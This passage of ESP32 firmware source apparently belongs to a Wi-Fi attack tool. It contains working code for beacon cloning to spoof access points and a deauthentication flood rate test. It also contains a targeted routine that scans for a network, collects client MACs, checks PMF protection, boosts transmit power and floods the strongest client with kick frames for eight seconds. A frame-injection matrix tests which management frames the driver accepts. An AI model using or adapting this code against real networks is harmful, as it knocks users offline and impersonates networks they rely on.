  wfApOnCh(a.ch);
  buildBeacon(a.ssid, a.bssid, true);
  wfBeginBusy();
  long sent = 0;
  while (wfBusy && !wfStopRequested()) {
    for (int k = 0; k < 16 && wfBusy && !wfStopRequested(); k++) {
      if (injectFrame(s_beacon, s_beaconLen)) sent++;
      delay(2);
    }
    wfSpamPrintf("clone sent=%ld", sent);
  }
  wfApOff();
  wfEndBusy();
  logf("[clone] '%s' sent=%ld", a.ssid, sent);
}

// Headless AP list dump (serial "wscan"): same path as menu scan.
static void wfScanTest() {
  int n = wfScanList(true);
  logf("[wscan] n=%d", n);
  for (int i = 0; i < n; i++)
    logf("[wscan] %d '%s' ch%d rssi%d", i, s_aps[i].ssid, s_aps[i].ch, s_aps[i].rssi);
}

// Flood rate probe (serial "dflood"): 500 frames, delay 0 vs 2 ms.
static void wfFloodTest() {
  int n = wfScanList(true);
  if (n <= 0) { logf("[dflood] no aps"); return; }
  ApInfo& a = s_aps[0];
  wfApOnCh(a.ch);
  buildDeauth(a.bssid);
  for (int d = 0; d <= 2; d += 2) {
    long sent = 0;
    uint32_t t0 = millis();
    for (int i = 0; i < 500; i++) {
      if (injectFrame(s_deauthFrame, 26) == ESP_OK) sent++;
      if (d) delay(d);
    }
    uint32_t ms = millis() - t0;
    logf("[dflood] delay=%dms %ld/500 %lums (%ld fps)", d, sent, ms,
         ms ? (long)sent * 1000 / ms : 0);
  }
  wfApOff();
}

// PMF (802.11w) probe: capture target beacon, parse MFR capable/required.
static volatile int s_pmfCap = -1, s_pmfReq = -1, s_pmfRsn = 0, s_pmfLen = 0;
static const uint8_t* s_pmfBssid = nullptr;
static void IRAM_ATTR pmfBeaconCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 36) return;
  if (memcmp(f + 16, s_pmfBssid, 6) != 0) return;   // A3 = BSSID
  if ((f[0] & 0xFC) != 0x80) return;                 // beacon subtype
  s_pmfCap = f[34] | (f[35] << 8);                   // capability info
  s_pmfLen = len;
  int o = 36;
  while (o + 2 <= len) {
    uint8_t tag = f[o], tlen = f[o + 1];
    if (tag == 48) {                                 // RSN IE
      s_pmfRsn = 1;
      int q = o + 4;                                 // skip tag+len+version
      if (q + 2 <= len) {
        int pc = f[q] | (f[q + 1] << 8); q += 2 + pc * 4;   // pairwise suites
        if (q + 2 <= len) {
          int ac = f[q] | (f[q + 1] << 8); q += 2 + ac * 4; // AKM suites
          if (q + 2 <= len) s_pmfReq = f[q] | (f[q + 1] << 8);
        }
      }
      break;
    }
    o += 2 + tlen;
  }
}
static void wfPmfCheck(const uint8_t* bssid) {
  s_pmfCap = s_pmfReq = -1;
  s_pmfRsn = 0;
  s_pmfBssid = bssid;
  esp_wifi_set_promiscuous_rx_cb(pmfBeaconCb);
  esp_wifi_set_promiscuous(true);
  uint32_t t0 = millis();
  while (millis() - t0 < 700 && s_pmfCap < 0) delay(5);
  esp_wifi_set_promiscuous(false);
  logf("[dtarg] pmf cap=%04x rsn=%d rsncap=%04x mfrCap=%d mfrReq=%d len=%d",
       s_pmfCap, s_pmfRsn, s_pmfReq, (s_pmfCap >> 10) & 1,
       s_pmfReq >= 0 ? (s_pmfReq >> 11) & 1 : -1, s_pmfLen);
}

// Headless DEAUTH TARGET replay (serial "dtarg [ssid]"): scan, pick AP
// (by ssid substring, else strongest), collect clients, unicast flood 8 s.
static void wfTargetTest(const char* ssid) {
  int n = wfScanList(true);
  logf("[dtarg] scan n=%d", n);
  int best = -1;
  for (int i = 0; i < n; i++) {
    logf("[dtarg] %d '%s' ch%d rssi%d", i, s_aps[i].ssid, s_aps[i].ch, s_aps[i].rssi);
    bool hit = !ssid || (s_aps[i].ssid[0] != 0 &&
               (strstr(s_aps[i].ssid, ssid) || strstr(ssid, s_aps[i].ssid)));
    if (hit && (best < 0 || s_aps[i].rssi > s_aps[best].rssi)) best = i;
  }
  if (best < 0) { logf("[dtarg] no match for '%s'", ssid ? ssid : "?"); return; }
  ApInfo& a = s_aps[best];
  memcpy(s_staTarget, a.bssid, 6);
  s_staN = 0;
  wfApOnCh(a.ch);
  esp_wifi_set_channel(a.ch, WIFI_SECOND_CHAN_NONE);
  logf("[dtarg] target '%s' ch%d, collect 12s (ping now)...", a.ssid, a.ch);
  wfStaCollect(12);
  logf("[dtarg] clients=%d", s_staN);
  for (int i = 0; i < s_staN; i++)
    logf("[dtarg] sta%d %02X:%02X:%02X:%02X:%02X:%02X rssi%d", i,
         s_stas[i].mac[0], s_stas[i].mac[1], s_stas[i].mac[2],
         s_stas[i].mac[3], s_stas[i].mac[4], s_stas[i].mac[5], s_stas[i].rssi);
  wfPmfCheck(a.bssid);
  esp_wifi_set_max_tx_power(84);
  esp_wifi_set_promiscuous_rx_cb(staRxCb);
  esp_wifi_set_promiscuous(true);
  // Focus the strongest client (the phone), not rotate over all.
  int focus = -1;
  for (int i = 0; i < s_staN; i++)
    if (focus < 0 || s_stas[i].rssi > s_stas[focus].rssi) focus = i;
  if (focus >= 0) logf("[dtarg] focus sta%d rssi%d", focus, s_stas[focus].rssi);
  // BASELINE: phone uplink rate with no attack (3 s), full RX.
  s_rxData = s_rxMgmt = 0;
  { uint32_t t0 = millis(); while (millis() - t0 < 3000) delay(5); }
  logf("[dtarg] baseline 3s rxData=%lu rxMgmt=%lu",
       (unsigned long)s_rxData, (unsigned long)s_rxMgmt);
  // FLOOD: kick frames at observable ~1k fps (8 s) so rx counters stay honest.
  s_rxData = s_rxMgmt = 0;
  wfBeginBusy();
  long sent = 0;
  uint32_t it = 0, t0 = millis();
  while (wfBusy && !wfStopRequested() && millis() - t0 < 8000) {
    if (focus >= 0) buildKickFrame(a.bssid, s_stas[focus].mac, it & 1);
    else            buildKickFrame(a.bssid, nullptr, it & 1);
    if (injectFrame(s_deauthFrame, 26) == ESP_OK) sent++;
    it++;
    delay(1);   // ~1k fps: keeps RX windows open for honest rx counters
  }
  esp_wifi_set_promiscuous(false);
  wfApOff();
  wfEndBusy();
  logf("[dtarg] flood sent=%ld rxData=%lu rxMgmt=%lu", sent,
       (unsigned long)s_rxData, (unsigned long)s_rxMgmt);
}

// Headless injection matrix (serial "dtest"): which FC the driver accepts.
static void dtry(const char* tag, wifi_interface_t ifx, const uint8_t* f, int len, bool sysSeq) {
  long sent = 0;
  esp_err_t last = ESP_OK;
  uint8_t b[136];
  for (int k = 0; k < 20; k++) {
    uint16_t s = s_seq++;
    memcpy(b, f, len);
    b[22] = (uint8_t)((s & 0x0F) << 4);
    b[23] = (uint8_t)(s >> 4);
    last = esp_wifi_80211_tx(ifx, b, len, sysSeq);
    if (last == ESP_OK) sent++;
    delay(2);
  }
  logf("[dtest] %s sent=%ld/20 err=0x%x", tag, sent, last);
}

static void wfDeauthTest() {
  esp_log_level_set("wifi", ESP_LOG_NONE);
  logf("[dtest] scan...");
  int n = wfScanList(true);
  if (n <= 0) { logf("[dtest] no APs"); return; }
  int best = 0;
  for (int i = 1; i < n; i++) if (s_aps[i].rssi > s_aps[best].rssi) best = i;
  ApInfo& a = s_aps[best];
  logf("[dtest] target '%s' ch%d rssi%d", a.ssid, a.ch, a.rssi);
  wfApOnCh(a.ch);
  uint8_t ourMac[6];
  char mb[18];
  snprintf(mb, sizeof mb, "%s", WiFi.softAPmacAddress().c_str());
  for (int k = 0; k < 6; k++) ourMac[k] = (uint8_t)strtoul(mb + k * 3, nullptr, 16);
  logf("[dtest] ourMAC %s", mb);
  static const uint8_t bcast[6] = { 0xFF,0xFF,0xFF,0xFF,0xFF,0xFF };
  uint8_t f[136];
  int len;
  auto mgmt = [&](uint8_t fc0, uint8_t flags, const uint8_t* a1, const uint8_t* a2, const uint8_t* a3, int bodyLen) {
    memset(f, 0, sizeof f);
    f[0] = fc0; f[1] = flags; f[2] = 0x3A; f[3] = 0x01;
    memcpy(f + 4, a1, 6); memcpy(f + 10, a2, 6); memcpy(f + 16, a3, 6);
    len = 24 + bodyLen;
  };
  mgmt(0xC0, 0x02, bcast, a.bssid, a.bssid, 2);
  f[24] = 0x02;
  dtry("deauth-fds seq0", WIFI_IF_AP, f, len, false);
  dtry("deauth-fds seq1", WIFI_IF_AP, f, len, true);
  mgmt(0xC0, 0, bcast, a.bssid, a.bssid, 2);
  f[24] = 0x02;
  dtry("deauth     seq0", WIFI_IF_AP, f, len, false);
  dtry("deauth     seq1", WIFI_IF_AP, f, len, true);
  wfApOff();
  logf("[dtest] done");
}
